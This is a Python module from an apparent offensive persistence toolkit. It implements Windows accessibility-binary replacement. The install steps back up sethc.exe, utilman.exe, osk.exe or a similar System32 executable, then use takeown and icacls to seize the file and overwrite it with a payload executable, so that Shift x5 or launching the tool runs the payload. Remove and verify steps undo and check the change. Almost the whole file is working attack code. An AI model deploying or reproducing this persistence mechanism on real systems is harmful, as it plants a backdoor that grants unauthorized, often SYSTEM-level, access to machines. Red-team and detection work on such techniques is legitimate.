"""Windows accessibility feature binary replacement persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import Param, RemoveFileStep, ShellStep, Step

SYS32 = r"%SystemRoot%\System32"
ALLOWED_TARGETS = (
    "sethc.exe",
    "utilman.exe",
    "osk.exe",
    "narrator.exe",
    "magnify.exe",
    "displayswitch.exe",
)


class AccessibilityTechnique(SairentoTechnique):
    id = "win-accessibility"
    name = "Accessibility Feature Replace (HKLM)"
    platform = "windows"
    privilege = "admin"
    difficulty = 3
    summary = (
        "Backs up an accessibility executable in System32 (e.g. sethc.exe) and replaces it "
        "with the payload executable. Trigger with Shift x5 or by launching the target."
    )
    params = [
        name_param(),
        Param(
            "target",
            "Accessibility target",
            default="sethc.exe",
            help="One of: sethc.exe, utilman.exe, osk.exe, narrator.exe, magnify.exe, displayswitch.exe",
            required=True,
            identity=True,
        ),
        payload_param(r"C:\Tools\payload.exe"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        target = (params.get("target") or "").strip().lower()
        if target and target not in ALLOWED_TARGETS:
            errors.append(
                "parameter 'target' must be one of: " + ", ".join(ALLOWED_TARGETS)
            )
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def _paths(self, params: Dict[str, str]):
        target = (params.get("target") or "").strip().lower()
        original = f"{SYS32}\\{target}"
        backup = f"{original}.bak"
        return target, original, backup

    def install_steps(self, ctx, params) -> List[Step]:
        _target, original, backup = self._paths(params)
        payload = params["payload"]
        return [
            ShellStep(
                f'if exist "{backup}" (ver >nul) else (copy /y "{original}" "{backup}" >nul)',
                "Backup original accessibility executable",
            ),
            ShellStep(f'takeown /f "{original}" >nul', "Take ownership of original executable"),
            ShellStep(
                f'icacls "{original}" /grant Administrators:F >nul',
                "Grant Administrators full control",
            ),
            ShellStep(f'copy /y "{payload}" "{original}" >nul', "Replace accessibility executable"),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        _target, original, backup = self._paths(params)
        return [
            ShellStep(
                f'if exist "{backup}" (copy /y "{backup}" "{original}" >nul) else (ver >nul)',
                "Restore original accessibility executable",
            ),
            RemoveFileStep(backup, "Remove accessibility backup"),
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        _target, _original, backup = self._paths(params)
        return [
            ShellStep(
                f'if exist "{backup}" (exit /b 0) else (exit /b 1)',
                "Check accessibility backup exists",
            )
        ]
